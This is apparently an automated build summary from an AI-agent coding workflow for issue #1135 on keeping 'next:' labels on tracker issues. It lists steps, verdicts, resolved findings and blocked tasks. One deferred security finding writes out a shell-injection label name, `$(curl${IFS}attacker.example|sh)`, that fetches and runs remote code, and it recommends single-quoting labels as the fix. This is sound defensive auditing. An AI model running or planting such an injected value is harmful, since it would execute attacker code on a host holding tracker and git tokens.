Verdict: CONCERNS
Failures: 0
<!-- verdict:end -->

# Build Summary

## Verdict

CONCERNS

- build-challenge round 1: LOW .bkit/core/workflows/bkit-design.md:600
- build-challenge round 2: MEDIUM .bkit/core/workflows/bkit-build.md:1390, out of goal — deferred
- build-plan-gaps-remediate (group 4) CONCERNS
- 2 deferral(s) from this run remain open

Plan tasks: 15 of 15 ticked in `docs/plans/202612/1135-keep-next-labels-plan.md`.

Publish: held

Docs: not synced (ship syncs on landing)

## Decisions Taken Without You

- build.verify Q1 — Task 11: taken as B) Fix now — the fix is mechanical and the combined call loses the failure label on some Linear teams. (ask:false, LOCAL). (`docs/plans/202612/logs/1135-keep-next-labels/build-decision-1-4.md`)

## Steps

<!-- prettier-ignore -->
| Step | Verdict | Failures | Attempts | Artifact |
| --- | --- | --- | --- | --- |
| build-start-workflow | - | - | 2 | - |
| build-worktree-setup | - | - | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-input-1.md` |
| build-branch-sync | - | - | 1 | - |
| build-plan-convert | - | - | 1 | `docs/plans/202612/1135-keep-next-labels-plan.md`, `docs/plans/202612/logs/1135-keep-next-labels/build-plan-check.md` |
| build-plan-current | - | - | 1 | - |
| build-group-start (group 1) | - | - | 1 | - |
| build-plan-tests (group 1) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-1-log.md` |
| build-tests-red (group 1) | - | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-1-1.md` |
| build-plan-tasks (group 1) | PASS | - | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-1-log.md` |
| build-plan-verify (group 1) | PASS | 0 | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-1-2.md` |
| build-plan-gaps-remediate (group 1) | FAIL | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-1-1-log.md` |
| build-decision | - | - | 4 | `docs/plans/202612/logs/1135-keep-next-labels/build-decision-1-4.md` |
| build-group-start (group 2) | - | - | 1 | - |
| build-plan-tests (group 2) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-2-log.md` |
| build-tests-red (group 2) | - | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-2-1.md` |
| build-plan-tasks (group 2) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-2-log.md` |
| build-plan-verify (group 2) | PASS | 0 | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-2-2.md` |
| build-plan-gaps-remediate (group 2) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-2-1-log.md` |
| build-group-gate (group 1) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-group-gate-1-2.md` |
| build-plan-verify-holistic | PASS | 0 | 4 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-holistic-1-4.md` |
| build-holistic-gate | PASS | - | 4 | `docs/plans/202612/logs/1135-keep-next-labels/build-holistic-gate-1-4.md` |
| build-challenge | CONCERNS | 0 | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-challenge-1.md`, `docs/plans/202612/logs/1135-keep-next-labels/build-challenge-2.md` |
| build-group-start (group 3) | - | - | 1 | - |
| build-plan-tests (group 3) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-3-log.md` |
| build-tests-red (group 3) | - | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-3-1.md` |
| build-plan-tasks (group 3) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-3-log.md` |
| build-plan-verify (group 3) | PASS | 0 | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-3-2.md` |
| build-plan-gaps-remediate (group 3) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-3-1-log.md` |
| build-challenge | CONCERNS | 0 | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-challenge-1.md`, `docs/plans/202612/logs/1135-keep-next-labels/build-challenge-2.md` |
| build-group-start (group 4) | - | - | 1 | - |
| build-plan-tests (group 4) | PASS | - | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-4-log.md` |
| build-tests-red (group 4) | - | - | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-4-2.md` |
| build-plan-tasks (group 4) | PASS | - | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-4-log.md` |
| build-plan-verify (group 4) | PASS | 0 | 4 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-4-4.md` |
| build-plan-gaps-remediate (group 4) | CONCERNS | - | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-4-3-log.md` |
| build-takeover | - | - | 1 | `docs/plans/202612/1135-keep-next-labels-plan.md` |
| build-plan-tests (group 5) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-5-log.md` |
| build-tests-red (group 5) | - | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-5-1.md` |
| build-group-gate (group 4) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-group-gate-4-4.md` |
| build-group-start (group 5) | - | - | 1 | - |
| build-plan-tasks (group 5) | PASS | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-5-log.md` |
| build-plan-verify (group 5) | PASS | 0 | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-5-1.md` |
| build-run-tests | PASS | 0 | 1 | `docs/plans/202612/logs/1135-keep-next-labels/run-tests-1.md` |

## Resolved Findings

- build-plan-tasks (group 1) FAIL, resolved by the Decision Pause (`docs/plans/202612/logs/1135-keep-next-labels/build-decision-1-1.md`), task 6, 6 verified
- build-plan-gaps-remediate (group 1) FAIL, resolved by the Decision Pause (`docs/plans/202612/logs/1135-keep-next-labels/build-decision-1-1.md`), task 6, 6 verified
- build-challenge round 1: HIGH .bkit/core/workflows/bkit-build.md:152, resolved by build-plan-verify (group 3, task 7)
- build-challenge round 1: MEDIUM .bkit/core/workflows/bkit-plan.md:506, resolved by build-plan-verify (group 3, task 8)
- build-challenge round 1: MEDIUM .bkit/core/engine/commands/workflow/workflows.ts:594, resolved by build-plan-verify (group 3, task 9)
- build-challenge round 1: MEDIUM .bkit/core/engine/commands/workflow/workflows.ts:648, resolved by build-plan-verify (group 3, task 10)
- build-challenge round 2: HIGH .bkit/core/workflows/bkit-auto.md:88, resolved by build-plan-verify (group 4, task 11)
- build-challenge round 2: MEDIUM .bkit/core/.bkit/workflows.md:1453, resolved by build-plan-verify (group 4, task 12)
- build-challenge round 2: MEDIUM .bkit/core/workflows/bkit-build.md:113, resolved by build-plan-verify (group 4, task 13)

## Assessment History

<!-- prettier-ignore -->
| Step | Verdict | Attempt | Artifact |
| --- | --- | --- | --- |
| build-start-workflow | - | - | - |
| build-worktree-setup | - | - | `docs/plans/202612/logs/1135-keep-next-labels/build-input-1.md` |
| build-branch-sync | - | - | - |
| build-plan-convert | - | 1 | `docs/plans/202612/1135-keep-next-labels-plan.md`, `docs/plans/202612/logs/1135-keep-next-labels/build-plan-check.md` |
| build-plan-current | - | 1 | - |
| build-group-start (group 1) | - | - | - |
| build-plan-tests (group 1) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-1-log.md` |
| build-tests-red (group 1) | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-1-1.md` |
| build-plan-tasks (group 1) | FAIL | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-1-log.md` |
| build-plan-verify (group 1) | CONCERNS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-1-1.md` |
| build-plan-gaps-remediate (group 1) | FAIL | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-1-1-log.md` |
| build-decision | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-decision-1-1.md` |
| build-group-start (group 2) | - | - | - |
| build-plan-tests (group 2) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-2-log.md` |
| build-tests-red (group 2) | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-2-1.md` |
| build-plan-tasks (group 2) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-2-log.md` |
| build-plan-verify (group 2) | CONCERNS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-2-1.md` |
| build-plan-gaps-remediate (group 2) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-2-1-log.md` |
| build-plan-verify (group 2) | PASS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-2-2.md` |
| build-plan-tasks (group 1) | PASS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-1-log.md` |
| build-plan-verify (group 1) | PASS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-1-2.md` |
| build-group-gate (group 1) | PASS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-group-gate-1-2.md` |
| build-plan-verify-holistic | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-holistic-1-1.md` |
| build-holistic-gate | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-holistic-gate-1-1.md` |
| build-start-workflow | - | - | - |
| build-worktree-setup | - | - | `docs/plans/202612/logs/1135-keep-next-labels/build-input-1.md` |
| build-plan-verify-holistic | PASS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-holistic-1-2.md` |
| build-holistic-gate | PASS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-holistic-gate-1-2.md` |
| build-challenge | CONCERNS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-challenge-1.md`, `docs/plans/202612/logs/1135-keep-next-labels/build-challenge-2.md` |
| build-decision | - | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-decision-1-2.md` |
| build-group-start (group 3) | - | - | - |
| build-plan-tests (group 3) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-3-log.md` |
| build-tests-red (group 3) | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-3-1.md` |
| build-plan-tasks (group 3) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-3-log.md` |
| build-plan-verify (group 3) | CONCERNS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-3-1.md` |
| build-plan-gaps-remediate (group 3) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-3-1-log.md` |
| build-plan-verify (group 3) | PASS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-3-2.md` |
| build-plan-verify-holistic | PASS | 3 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-holistic-1-3.md` |
| build-holistic-gate | PASS | 3 | `docs/plans/202612/logs/1135-keep-next-labels/build-holistic-gate-1-3.md` |
| build-challenge | CONCERNS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-challenge-1.md`, `docs/plans/202612/logs/1135-keep-next-labels/build-challenge-2.md` |
| build-decision | - | 3 | `docs/plans/202612/logs/1135-keep-next-labels/build-decision-1-3.md` |
| build-group-start (group 4) | - | - | - |
| build-plan-tests (group 4) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-4-log.md` |
| build-tests-red (group 4) | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-4-1.md` |
| build-plan-tasks (group 4) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-4-log.md` |
| build-plan-verify (group 4) | CONCERNS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-4-1.md` |
| build-plan-gaps-remediate (group 4) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-4-1-log.md` |
| build-plan-verify (group 4) | CONCERNS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-4-2.md` |
| build-decision | - | 4 | `docs/plans/202612/logs/1135-keep-next-labels/build-decision-1-4.md` |
| build-plan-tests (group 4) | PASS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-4-log.md` |
| build-tests-red (group 4) | - | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-4-2.md` |
| build-plan-tasks (group 4) | PASS | 2 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-4-log.md` |
| build-plan-verify (group 4) | CONCERNS | 3 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-4-3.md` |
| build-takeover | - | - | `docs/plans/202612/1135-keep-next-labels-plan.md` |
| build-plan-gaps-remediate (group 4) | CONCERNS | 3 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-4-3-log.md` |
| build-plan-tests (group 5) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tests-5-log.md` |
| build-tests-red (group 5) | - | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-tests-red-5-1.md` |
| build-plan-verify (group 4) | PASS | 4 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-4-4.md` |
| build-group-gate (group 4) | PASS | 4 | `docs/plans/202612/logs/1135-keep-next-labels/build-group-gate-4-4.md` |
| build-group-start (group 5) | - | - | - |
| build-plan-tasks (group 5) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-tasks-5-log.md` |
| build-plan-verify (group 5) | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-5-1.md` |
| build-plan-verify-holistic | PASS | 4 | `docs/plans/202612/logs/1135-keep-next-labels/build-plan-verify-holistic-1-4.md` |
| build-holistic-gate | PASS | 4 | `docs/plans/202612/logs/1135-keep-next-labels/build-holistic-gate-1-4.md` |
| build-run-tests | PASS | 1 | `docs/plans/202612/logs/1135-keep-next-labels/run-tests-1.md` |

## Challenge

- Task 7 — HIGH — ticked (`docs/plans/202612/1135-keep-next-labels-plan.md`)
- Task 8 — MEDIUM — ticked (`docs/plans/202612/1135-keep-next-labels-plan.md`)
- Task 9 — MEDIUM — ticked (`docs/plans/202612/1135-keep-next-labels-plan.md`)
- Task 10 — MEDIUM — ticked (`docs/plans/202612/1135-keep-next-labels-plan.md`)
- Task 11 — HIGH — ticked (`docs/plans/202612/1135-keep-next-labels-plan.md`)
- Task 12 — MEDIUM — ticked (`docs/plans/202612/1135-keep-next-labels-plan.md`)
- Task 13 — MEDIUM — ticked (`docs/plans/202612/1135-keep-next-labels-plan.md`)
- Task 14 — MEDIUM — ticked (`docs/plans/202612/1135-keep-next-labels-plan.md`)
- LOW, deferred: 1135-keep-next-labels-challenge-low-bkit-core-workflows-bkit-design-md-600-1a697e6e — LOW build challenge finding at .bkit/core/workflows/bkit-design.md:600: A design run that resumes into Step 12 (session lost after `design-workstream-suggest` was recorded DONE) has no `PLANS` held, because only Step 11 sets it, so the new close write either queues `next:plan` on a parent split into 2+ child plans or passes the literal `--next={NEXT}`, exits 2 and takes the Failure Path after `branches land` has already landed the design on `dev`. Done when: Step 12 sub-step 3 re-runs the read-only `plans parse --artifact=docs/plans/{YYYYMM}/logs/{FID}/design-v3-organised.md` when `PLANS` is not held (the resume path, which re-runs only Steps 1-2 per `.bkit/core/workflows/bkit-design.md:49`) before it sets `NEXT`, so the queue label always matches the design's plan count.
- Out of goal, MEDIUM, deferred: 1135-keep-next-labels-challenge-out-of-goal-bkit-core-workflows-bkit-build-md-1390-c44ea634 — Out-of-goal MEDIUM build challenge finding at .bkit/core/workflows/bkit-build.md:1390: A tracker user who can create labels names one `$(curl${IFS}attacker.example|sh)` (Jira edit, Linear member, GitHub triage); each new close re-read pastes it into `{LABEL_FLAGS}` as an unquoted `--label=<name>` in fenced bash, so the close write runs it on the agent host with the run's tracker and git tokens (a plain `good first issue` label splits into stray argv and exits 2 after the work has landed). Done when: Every `{LABEL_FLAGS}` definition this diff adds (`.bkit/core/workflows/bkit-build.md:1390` and `:1526`, `.bkit/core/workflows/bkit-debug.md:922`, `.bkit/core/workflows/bkit-design.md:601`, `.bkit/core/workflows/bkit-plan.md:505`) tells the agent to pass each re-read label as one single-quoted argument (`--label='<name>'`, an embedded `'` written as `'\''`), the way `.bkit/core/engine/audits/templates/auto-route-marker.integration.test.ts:79` already fills it, so a label named `$(id)` or `good first issue` reaches `issues labels --write` as one literal argv entry and nothing in it is expanded (docs/security.md § Trust boundaries "Pass variable arguments as argv"; `.agents/rules.md` **Workflow bash blocks**).. Tests: `.bkit/core/engine/audits/workflows/workflow-shape.test.ts` `close next-label snapshots single-quote each label name` fails on the rendered github, linear and jira design, plan, build and debug Close Workflow blocks, whose `{LABEL_FLAGS}` definition before each `issues labels --write --next=` line reads "one `--label=<name>` per `LABELS` entry" with no quoting rule

## Tests

- Attempt 1: PASS, failures 0, ran `pnpm bkit:gate:static-unit-integration`

## Tests that changed hands

- TASK 1 → TASK 6: `bkit issues labels --write --next writes next:* alongside phase across github, linear, and jira` changed hands, not proven failing
- TASK 2 → TASK 9: `workflows fail adds next:debug only when --next-step targets /bkit-debug` recorded failing
- TASK 2 → TASK 9: `auto failure uses issues labels and preserves unrelated labels without next:debug` recorded failing
- TASK 14 → TASK 15: `auto Linear failure fallback writes labels and state in separate calls` changed hands, not proven failing
- TASK 15 added by the build: takes over `auto Linear failure fallback writes labels and state in separate calls` in `.bkit/core/engine/tools/instructions.test.ts` from TASK 14 — build-plan-gaps-remediate in group 4 changed the recorded planned test from TASK 14 at blob 44ba635293bd0032611e711ffca43479fabcfd8b

## Risks and Action Items

- BLOCKED — Gap 1: TASK 1 three-provider next-label test is not green — The immutable planned fixture returns fields.labels for executeRead while readLabels uses getJiraIssue with view evidence. The authorized test writer must correct that response and prove baseline-red and implementation-green with the same name and assertions; this code step preserves the test and production contract (build-tests-green-1-1.md; .bkit/core/engine/commands/workflow/issues.test.ts:205; .bkit/core/engine/commands/workflow/tracker.ts:1054). (`docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-1-1-log.md`)
- BLOCKED — Gap 2: TASK 5 affected suites do not all pass — The same Task 1 Jira fixture blocks the passing-suite criterion. No production change can correctly repair its unsupported response contract. No tests, generation or unchanged known-failing changed-file gate were rerun in this attempt, as directed; the existing green audit retains one failed and 110 passed issues tests (build-tests-green-1-1.md; build-plan-tasks-1-log.md). (`docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-1-1-log.md`)
- BLOCKED — TASK 14: test "auto Linear failure fallback writes labels and state in separate calls" in .bkit/core/engine/tools/instructions.test.ts — the fix needs a planned-test rewrite (match /mcp__linear__save_issue\(\{[^}]*\}\)/g stops at the first } inside {ISSUE_ID} and matches 0 calls; lazy /mcp__linear__save_issue\(\{.*?\}\)/g matches the two calls); bkit steps finish refused the edit (exit 11) and handed the rewrite to takeover TASK 15; the test is restored to its recorded baseline blob 44ba635293bd0032611e711ffca43479fabcfd8b and stays red until TASK 15 (`docs/plans/202612/logs/1135-keep-next-labels/build-plan-gaps-remediate-4-3-log.md`)

## Recommended Next Step

```text
/bkit-ship #1135
```
